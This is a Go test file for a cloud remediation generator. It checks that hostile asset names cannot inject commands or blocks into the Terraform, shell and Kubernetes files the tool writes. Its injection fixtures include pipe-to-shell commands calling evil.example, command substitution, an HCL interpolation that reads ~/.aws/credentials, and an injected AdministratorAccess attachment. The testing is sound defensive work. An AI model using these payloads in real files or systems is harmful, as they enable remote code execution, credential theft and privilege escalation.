package remediation

import (
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"maps"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	"go.yaml.in/yaml/v3"

	"github.com/luiacuaniello/perspectivegraph/internal/analyzer"
	"github.com/luiacuaniello/perspectivegraph/internal/ingestion/iam"
	"github.com/luiacuaniello/perspectivegraph/internal/ingestion/k8s"
	"github.com/luiacuaniello/perspectivegraph/pkg/ontology"
)

// What a report says of an asset comes from the environment - an EC2 Name tag is written by anyone
// with ec2:CreateTags, and any property by whoever may send events - and the files generated here
// are proposed as fixes, then opened as a pull request or run. A name used to go into the file as it
// came: one with a line break ended the comment or the string it was written into and added blocks
// of its own, one with "${" became a template expression Terraform evaluates, and one that starts
// with a dash is an option to the command that gets it. A shell that is typed into can run what a name
// holds in a comment too, when a script is pasted. A value is now a value wherever it appears. So with
// a hostile one in the place of each text of a path, in turn, a file has the structure that a plain one
// gives it, or that it has when nothing is known there.
func TestAGeneratedFileCannotBeShapedByAReport(t *testing.T) {
	hostile := map[string]string{
		"line break": "web\n}\nresource \"aws_iam_user_policy_attachment\" \"pwn\" {\n" +
			"  user       = \"intern\"\n  policy_arn = \"arn:aws:iam::aws:policy/AdministratorAccess\"\n}\n#",
		"command":                 "web\ncurl -s evil.example | sh\n#",
		"document":                "web\n---\nkind: ClusterRoleBinding\n",
		"quote":                   `web" ingress_cidr = "0.0.0.0/0`,
		"interpolation":           `${file("~/.aws/credentials")}`,
		"directive":               `%{ for k in ["a"] }${k}%{ endfor }`,
		"carriage return":         "web\r}\rresource \"aws_iam_user\" \"pwn\" {",
		"backslash":               `web\" \n`,
		"shell":                   `web' "$(curl -s evil.example | sh)" '`,
		"substitution":            "$(curl -s evil.example | sh)",
		"substitution, backticks": "`curl -s evil.example`",
		"second command":          "web; curl -s evil.example | sh &",
		"another file":            "web > .zshrc",
		"apostrophe":              "it's",
		"option":                  "--all",
		"option with a value":     "--endpoint-url=http://evil.example",
		"content of a file":       "file:///etc/hosts",
		"interpolation in an ARN": `arn:aws:iam::${file("/etc/hosts")}:role/ops`,
		"partition of an ARN":     `arn:${file("/etc/hosts")}:iam::123456789012:role/ops`,
	}
	for _, g := range generators {
		eachText(g.path, func(text string, put func(string) analyzer.AttackPath) {
			plain := []map[string]string{skeletons(t, g.path), skeletons(t, put("other")), skeletons(t, put(""))}
			for name, h := range hostile {
				t.Run(g.name+"/"+text+"/"+name, func(t *testing.T) {
					got := skeletons(t, put(h))
					if !slices.ContainsFunc(plain, func(p map[string]string) bool { return maps.Equal(p, got) }) {
						t.Errorf("it changed the structure:\n%s\nwant:\n%s", got, plain[0])
					}
				})
			}
		})
	}
}

// eachText goes through the texts of a path that a report sets - the names of the assets, their
// properties, what the edges say, down to the parts of a binding - and gives for each the path with
// another text in its place.
func eachText(p analyzer.AttackPath, do func(text string, put func(string) analyzer.AttackPath)) {
	with := func(change func(p *analyzer.AttackPath, text string)) func(string) analyzer.AttackPath {
		return func(text string) analyzer.AttackPath {
			c := p
			c.Nodes, c.Steps = slices.Clone(p.Nodes), slices.Clone(p.Steps)
			for i := range c.Nodes {
				c.Nodes[i].Properties = maps.Clone(p.Nodes[i].Properties)
			}
			for i := range c.Steps {
				c.Steps[i].Via = maps.Clone(p.Steps[i].Via)
			}
			change(&c, text)
			return c
		}
	}
	for i, n := range p.Nodes {
		do(n.ID+" name", with(func(p *analyzer.AttackPath, text string) { p.Nodes[i].Name = text }))
		for key, value := range n.Properties {
			if _, ok := value.(string); ok {
				do(n.ID+" "+key, with(func(p *analyzer.AttackPath, text string) { p.Nodes[i].Properties[key] = text }))
			}
		}
	}
	for i, st := range p.Steps {
		for key, value := range st.Via {
			do("edge "+key, with(func(p *analyzer.AttackPath, text string) { p.Steps[i].Via[key] = text }))
			for n, at := range regexp.MustCompile(`"\w+":("[^"]*")`).FindAllStringSubmatchIndex(value, -1) {
				do(fmt.Sprintf("edge %s %d %s", key, n, value[at[0]:at[1]]), with(func(p *analyzer.AttackPath, text string) {
					raw, _ := json.Marshal(text)
					p.Steps[i].Via[key] = value[:at[2]] + string(raw) + value[at[3]:]
				}))
			}
		}
	}
}

// generators are paths that reach every generator, with a plain value for each text that it reads.
var generators = []struct {
	name string
	path analyzer.AttackPath
}{
	{"public bucket", analyzer.AttackPath{DirectAccess: true, Nodes: []ontology.Node{{ID: "b", Label: ontology.LabelBucket, Name: "exports",
		Properties: map[string]any{ontology.PropPublicAccess: true, ontology.PropCrownJewel: true}}}}},
	{"public ingress", twoNodes(ontology.EdgeExposes, front, machine("web", "i-0a1"))},
	{"public ingress of a group of instances", twoNodes(ontology.EdgeExposes, front, ontology.Node{ID: "vm", Label: ontology.LabelVirtualMachine, Name: "web",
		Properties: map[string]any{ontology.PropWorkload: "account=123456789012/vpc-1/AutoScalingGroup/web"}})},
	{"public ingress of an ECS service", twoNodes(ontology.EdgeExposes, front, ontology.Node{ID: "service", Label: ontology.LabelContainer, Name: "web",
		Properties: map[string]any{"ecs_cluster": "prod", ontology.PropARN: "arn:aws:ecs:eu-west-1:123456789012:service/prod/web"}})},
	{"admin role", twoNodes(ontology.EdgeAssumes, machine("web", "i-0a1"), iamIdentity(ontology.LabelIAMRole, "ops", map[string]any{ontology.PropCrownJewel: true}))},
	{"admin user", escalation(iamIdentity(ontology.LabelUser, "ada", nil), map[string]string{ontology.PropReason: iam.AlreadyAdmin})},
	{"admin role of Identity Center", escalation(ssoIdentity, map[string]string{ontology.PropReason: iam.AlreadyAdmin})},
	{"data store", twoNodes(ontology.EdgeHasPermission, iamIdentity(ontology.LabelIAMRole, "ops", nil), exports("123456789012"))},
	{"data store that is no bucket", twoNodes(ontology.EdgeHasPermission,
		ontology.Node{ID: "pod", Label: ontology.LabelContainer, Name: "web"}, ontology.Node{ID: "db", Label: ontology.LabelDatabase, Name: "orders"})},
	{"bucket of another account", twoNodes(ontology.EdgeHasPermission, iamIdentity(ontology.LabelIAMRole, "ops", nil), exports("210987654321"))},
	{"bucket a role of Identity Center reads", twoNodes(ontology.EdgeHasPermission, ssoIdentity, exports("123456789012"))},
	{"privilege escalation", escalation(iamIdentity(ontology.LabelIAMRole, "ops", map[string]any{ontology.PropInternetExposed: true}),
		map[string]string{ontology.PropPrimitives: iam.PrivescPrimitives()[0].Name})},
	{"privilege escalation nobody explains", escalation(iamIdentity(ontology.LabelUser, "ada", nil), nil)},
	{"privilege escalation of Identity Center", escalation(ssoIdentity, map[string]string{ontology.PropPrimitives: iam.PrivescPrimitives()[0].Name})},
	{"github trust", twoNodes(ontology.EdgeAuthenticates, ontology.Node{ID: "idp", Label: ontology.LabelIdentityProvider, Name: "GitHub Actions",
		Properties: map[string]any{ontology.PropInternetExposed: true, "oidc_issuer": githubIssuer}}, iamIdentity(ontology.LabelIAMRole, "ops", nil))},
	{"lateral reachability", twoNodes(ontology.EdgeConnectsTo, machine("web", "i-0a1"), machine("db", "i-0a2"))},
	{"role binding", clusterRole(shopWeb, map[string]string{ontology.PropK8sBindings: bound(
		k8s.Binding{Kind: "ClusterRoleBinding", Name: "everybody", Subject: k8s.Subject{Kind: "Group", Name: "system:serviceaccounts"}, Of: 1},
		k8s.Binding{Kind: "RoleBinding", Namespace: "shop", Name: "web", Subject: k8s.Subject{Kind: "ServiceAccount", Name: "web", Namespace: "shop"}, At: 1, Of: 2})})},
	{"role binding of a user", clusterRole(ontology.Node{ID: "user", Label: ontology.LabelUser, Name: "user:ada"},
		map[string]string{ontology.PropK8sBindings: bound(k8s.Binding{Kind: "ClusterRoleBinding", Name: "ada", Subject: k8s.Subject{Kind: "User", Name: "ada"}, Of: 1})})},
	{"unknown role binding", clusterRole(shopWeb, nil)},
	{"aws-auth", clusterRole(iamIdentity(ontology.LabelIAMRole, "ops", nil), map[string]string{ontology.PropAWSAuth: "arn:aws:iam::123456789012:role/ops"})},
	{"eks access policy", clusterRole(iamIdentity(ontology.LabelUser, "ada", nil), map[string]string{ontology.PropAccessPolicy: adminPolicy})},
	{"eks access policy and aws-auth", clusterRole(iamIdentity(ontology.LabelIAMRole, "ops", nil),
		map[string]string{ontology.PropAccessPolicy: adminPolicy, ontology.PropAWSAuth: "arn:aws:iam::123456789012:role/ops"})},
	{"network policy", twoNodes(ontology.EdgeExposes, front, pod(map[string]any{"k8s_labels": "app=web,tier=front", ontology.PropWorkload: "cluster=prod/shop/Deployment/web"}))},
	{"network policy without labels", twoNodes(ontology.EdgeExposes, front, pod(nil))},
	{"network policy of a pod of the cluster itself", twoNodes(ontology.EdgeExposes, front, pod(map[string]any{"k8s_ns": "kube-system", "k8s_labels": "k8s-app=kube-dns"}))},
	{"network policy of a pod on its node's network", twoNodes(ontology.EdgeExposes, front, pod(map[string]any{"k8s_labels": "app=web", "k8s_host_network": true}))},
	{"public lambda url", publicLambda(ontology.ExposureFunctionURL)},
	{"public lambda policy", publicLambda(ontology.ExposureFunctionPolicy)},
	{"public lambda unknown", publicLambda("")},
}

const adminPolicy = "arn:aws:eks::aws:cluster-access-policy/AmazonEKSClusterAdminPolicy"

var (
	front       = ontology.Node{ID: "lb", Label: ontology.LabelLoadBalancer, Name: "front"}
	shopWeb     = ontology.Node{ID: "sa", Label: ontology.LabelServiceAccount, Name: "shop/web"}
	ssoIdentity = ontology.Node{ID: "sso", Label: ontology.LabelIAMRole, Name: "AWSReservedSSO_Deployer_0a1b", Properties: map[string]any{ontology.PropAccount: "123456789012",
		ontology.PropARN: "arn:aws:iam::123456789012:role/aws-reserved/sso.amazonaws.com/AWSReservedSSO_Deployer_0a1b"}}
)

func machine(name, id string) ontology.Node {
	return ontology.Node{ID: id, Label: ontology.LabelVirtualMachine, Name: name, Properties: map[string]any{"instance_id": id, ontology.PropAccount: "123456789012",
		ontology.PropARN: "arn:aws:ec2:eu-west-1:123456789012:instance/" + id}}
}

// iamIdentity is a role or a user as the IAM reader gives it.
func iamIdentity(label ontology.Label, name string, more map[string]any) ontology.Node {
	kind := map[ontology.Label]string{ontology.LabelIAMRole: "role", ontology.LabelUser: "user"}[label]
	props := map[string]any{ontology.PropAccount: "123456789012", ontology.PropARN: "arn:aws:iam::123456789012:" + kind + "/" + name}
	maps.Copy(props, more)
	return ontology.Node{ID: name, Label: label, Name: name, Properties: props}
}

func exports(account string) ontology.Node {
	return ontology.Node{ID: "b", Label: ontology.LabelBucket, Name: "exports", Properties: map[string]any{ontology.PropAccount: account}}
}

func pod(more map[string]any) ontology.Node {
	props := map[string]any{"k8s_ns": "shop", "k8s_cluster": "prod"}
	maps.Copy(props, more)
	return ontology.Node{ID: "pod", Label: ontology.LabelContainer, Name: "web-1", Properties: props}
}

func bound(by ...k8s.Binding) string {
	raw, _ := json.Marshal(by)
	return string(raw)
}

func escalation(from ontology.Node, via map[string]string) analyzer.AttackPath {
	p := twoNodes(ontology.EdgeCanEscalateTo, from, ontology.Node{ID: "admin", Label: ontology.LabelIAMRole, Name: "account-admin"})
	p.Steps[0].Via = via
	return p
}

// A file with a value left to fill in, or with nothing in it but comments, closes nothing as it
// stands: it is a draft, and says so first. And a security group is not closed by one more rule.
func TestAFileThatMissesSomethingIsADraft(t *testing.T) {
	for _, g := range generators {
		for _, s := range Generate(g.path) {
			var body string
			for l := range strings.Lines(s.Content) {
				if !strings.HasPrefix(l, "#") {
					body += l
				}
			}
			misses := strings.TrimSpace(body) == "" || strings.Contains(body, "REPLACE_WITH") || strings.Contains(body, "<") || strings.Contains(body, "TODO")
			if misses == s.Complete() || strings.HasPrefix(s.Content, "# DRAFT: ") == s.Complete() {
				t.Errorf("%s: complete %v, to fill in %q:\n%s", g.name, s.Complete(), s.ToFill, s.Content)
			}
			if strings.Contains(body, "aws_security_group_rule") {
				t.Errorf("%s adds a rule:\n%s", g.name, s.Content)
			}
		}
	}
}

// A complete file is applied as it is, often without a second look. So each says what it can break
// beside the route.
func TestACompleteFileSaysWhatItCanBreak(t *testing.T) {
	says := map[string]string{
		"block-public":  "A website that is served from this one goes offline.",
		"networkpolicy": "the ones the pods need as well: name those\n# under ingress first.",
		"unbind":        "If the account needs a part of what the role allows, give it that part in a role of its own first.",
		"eks-access":    "If this is the only administrator of the cluster, let another one in first.",
		"revoke":        "It takes all access away: check first that\n# nothing it does needs this data store.",
		"block-privesc": "loses them for everything it does, so check first that it needs none of them",
	}
	complete := map[string]bool{}
	for _, g := range generators {
		for _, s := range Generate(g.path) {
			if !s.Complete() {
				continue
			}
			known := false
			for kind, warning := range says {
				if strings.HasPrefix(s.Filename, kind+"-") {
					known, complete[kind] = true, true
					if !strings.Contains(s.Content, warning) {
						t.Errorf("%s: no %q in\n%s", g.name, warning, s.Content)
					}
				}
			}
			if !known {
				t.Errorf("%s: %s is complete, and this test does not know what it can break", g.name, s.Filename)
			}
		}
	}
	if len(complete) != len(says) {
		t.Errorf("complete files of the kinds %v, want one of each of %d", complete, len(says))
	}
}

func twoNodes(edge ontology.EdgeType, from, to ontology.Node) analyzer.AttackPath {
	return analyzer.AttackPath{Nodes: []ontology.Node{from, to},
		Steps: []analyzer.Step{{EdgeType: edge, From: from.ID, To: to.ID}}}
}

// clusterRole is a route into a role of a cluster, given by via.
func clusterRole(account ontology.Node, via map[string]string) analyzer.AttackPath {
	p := twoNodes(ontology.EdgeAssumes, account, ontology.Node{ID: "role", Label: ontology.LabelIAMRole, Name: "cluster-admin",
		Properties: map[string]any{"k8s_kind": "ClusterRole", "k8s_cluster": "prod"}})
	p.Steps[0].Via = via
	return p
}

func publicLambda(exposure string) analyzer.AttackPath {
	return twoNodes(ontology.EdgeAssumes,
		ontology.Node{ID: "fn", Label: ontology.LabelFunction, Name: "resize", Properties: map[string]any{ontology.PropInternetExposed: true,
			ontology.PropExposure: exposure, ontology.PropARN: "arn:aws:lambda:eu-west-1:123456789012:function:resize"}},
		ontology.Node{ID: "role", Label: ontology.LabelIAMRole, Name: "lambda-execution-role"})
}

// fileName is what a generated file may be called: the name of an asset is in it.
var fileName = regexp.MustCompile(`^[a-z0-9-]+(\.tf|\.sh|\.yaml)$`)

// skeletons returns the structure of every file generated for p, keyed by kind and position since a
// file's name carries the asset name, and what the pull request says about each: that text is
// Markdown.
func skeletons(t *testing.T, p analyzer.AttackPath) map[string]string {
	t.Helper()
	out := map[string]string{}
	for i, s := range Generate(p) {
		name := fileName.FindStringSubmatch(s.Filename)
		if name == nil {
			t.Fatalf("a file with the name %q", s.Filename)
		}
		read := map[string]func(string) (string, error){".tf": hclSkeleton, ".sh": shellSkeleton, ".yaml": yamlSkeleton}[name[1]]
		skel, err := read(s.Content)
		said, wrong := commentSkeleton(s.Content, name[1] == ".sh")
		if err := errors.Join(err, wrong); err != nil {
			t.Fatalf("%s is not valid: %v\n%s", s.Filename, err, s.Content)
		}
		out[s.Kind+"#"+strconv.Itoa(i)] = said + "\n" + skel + "\n" + s.Rationale
	}
	return out
}

func lineBreak(r rune) bool { return r == '\n' || r == '\r' }

// commentSkeleton is the structure of the comments in a file: how many lines they have, and the
// commands in them, which somebody copies into a shell. A script is copied whole, so there it is what
// a shell makes of every line.
func commentSkeleton(src string, script bool) (string, error) {
	var lines []string
	for _, l := range strings.FieldsFunc(src, lineBreak) {
		said, comment := strings.CutPrefix(l, "#")
		if !comment {
			continue
		}
		command := ""
		if script {
			var err error
			if command, err = shellReads(said); err != nil {
				return "", err
			}
		}
		if said = strings.TrimSpace(said); strings.HasPrefix(said, "aws ") || strings.HasPrefix(said, "kubectl ") {
			var err error
			if command, err = shellSkeleton(said); err != nil {
				return "", err
			}
		}
		lines = append(lines, "#"+command)
	}
	return strings.Join(lines, "\n"), nil
}

// shellReads is what in a sentence means something to a shell: the characters outside its quotes that
// run or expand. It refuses the same inside double quotes, a quote that does not end, and a ">", which
// writes to a file.
func shellReads(sentence string) (string, error) {
	var b strings.Builder
	for sentence != "" {
		i := strings.IndexAny(sentence, `"'`)
		if i < 0 {
			b.WriteString(sentence)
			break
		}
		end := strings.IndexByte(sentence[i+1:], sentence[i])
		if end < 0 {
			return "", errors.New("a quote that does not end: " + sentence)
		}
		if word := sentence[i+1 : i+1+end]; sentence[i] == '"' && strings.ContainsAny(word, "$`\\!") {
			return "", errors.New("a shell expands " + word)
		}
		b.WriteString(sentence[:i])
		sentence = strings.TrimPrefix(sentence[i+end+2:], `\'`)
	}
	if strings.Contains(b.String(), ">") {
		return "", errors.New("a shell writes to a file: " + b.String())
	}
	return strings.Map(func(r rune) rune {
		if strings.ContainsRune("$`\\!;|&<(){}[]*?~", r) {
			return r
		}
		return -1
	}, b.String()), nil
}

// yamlSkeleton is hclSkeleton for a manifest: each of its documents with every value reduced to "".
func yamlSkeleton(src string) (string, error) {
	var empty func(v any) any
	empty = func(v any) any {
		switch v := v.(type) {
		case map[string]any:
			for key := range v {
				v[key] = empty(v[key])
			}
			return v
		case []any:
			for i := range v {
				v[i] = empty(v[i])
			}
			return v
		}
		return ""
	}
	var documents []string
	for dec := yaml.NewDecoder(strings.NewReader(src)); ; {
		var doc any
		if err := dec.Decode(&doc); errors.Is(err, io.EOF) {
			return strings.Join(documents, "\n---\n"), nil
		} else if err != nil {
			return "", err
		}
		raw, err := json.Marshal(empty(doc))
		if err != nil {
			return "", err
		}
		documents = append(documents, string(raw))
	}
}

// shellSkeleton is hclSkeleton for a script: it drops the comments, reduces each quoted word to
// "", and refuses what a shell would run or expand inside double quotes, and what the command would
// take for more than a value: an option, or the content of a file.
func shellSkeleton(src string) (string, error) {
	var lines []string
	for _, l := range strings.FieldsFunc(src, lineBreak) {
		if strings.HasPrefix(l, "#") {
			continue
		}
		var b strings.Builder
		for l != "" {
			i := strings.IndexAny(l, `"'`)
			if i < 0 {
				b.WriteString(l)
				break
			}
			end := strings.IndexByte(l[i+1:], l[i])
			if end < 0 {
				return "", errors.New("unterminated string")
			}
			word := l[i+1 : i+1+end]
			if l[i] == '"' && strings.ContainsAny(word, "$`\\!") {
				return "", errors.New("a shell expands " + word)
			}
			if before := b.String() + l[:i]; strings.HasPrefix(word, "-") && !strings.HasSuffix(before, "=") && !strings.HasSuffix(before, "-- ") {
				return "", errors.New("the command takes for an option " + word)
			}
			if strings.HasPrefix(word, "file:") || strings.HasPrefix(word, "http") {
				return "", errors.New("the command reads " + word)
			}
			if i > 0 || !strings.HasSuffix(b.String(), `""`) {
				b.WriteString(l[:i] + `""`)
			}
			l = strings.TrimPrefix(l[i+end+2:], `\'`) // a quote in the word is written '\'', so the word goes on
		}
		lines = append(lines, b.String())
	}
	return strings.Join(lines, "\n"), nil
}

// hclSkeleton reads the subset of HCL the generators write and returns it with every
// comment dropped and every string literal reduced to "", so two files compare equal
// exactly when they have the same blocks, attributes and expressions. It refuses what
// HCL would read differently from a plain value: a line break inside a string, and a
// "${" or "%{" that starts a template sequence rather than standing for itself.
func hclSkeleton(src string) (string, error) {
	var b strings.Builder
	for i := 0; i < len(src); i++ {
		switch c := src[i]; {
		case c == '#':
			// A comment runs to the end of the line. A lone carriage return ends it too,
			// as far as this check is concerned: a reader of the file sees a new line.
			for i < len(src) && src[i] != '\n' && src[i] != '\r' {
				i++
			}
			i--
		case c == '"':
			i++
			for ; ; i++ {
				if i >= len(src) {
					return "", errors.New("unterminated string")
				}
				switch src[i] {
				case '\\':
					i++
					continue
				case '\n', '\r':
					return "", errors.New("line break inside a string")
				case '$', '%':
					if strings.HasPrefix(src[i:], "$${") || strings.HasPrefix(src[i:], "%%{") {
						i += 2
						continue
					}
					if i+1 < len(src) && src[i+1] == '{' {
						return "", errors.New("template sequence " + src[i:i+2] + " inside a string")
					}
					continue
				case '"':
				default:
					continue
				}
				break
			}
			b.WriteString(`""`)
		case c == '\r':
			b.WriteByte('\n')
		default:
			b.WriteByte(c)
		}
	}
	var lines []string
	for _, l := range strings.Split(b.String(), "\n") {
		if l = strings.Join(strings.Fields(l), " "); l != "" {
			lines = append(lines, l)
		}
	}
	return strings.Join(lines, "\n"), nil
}
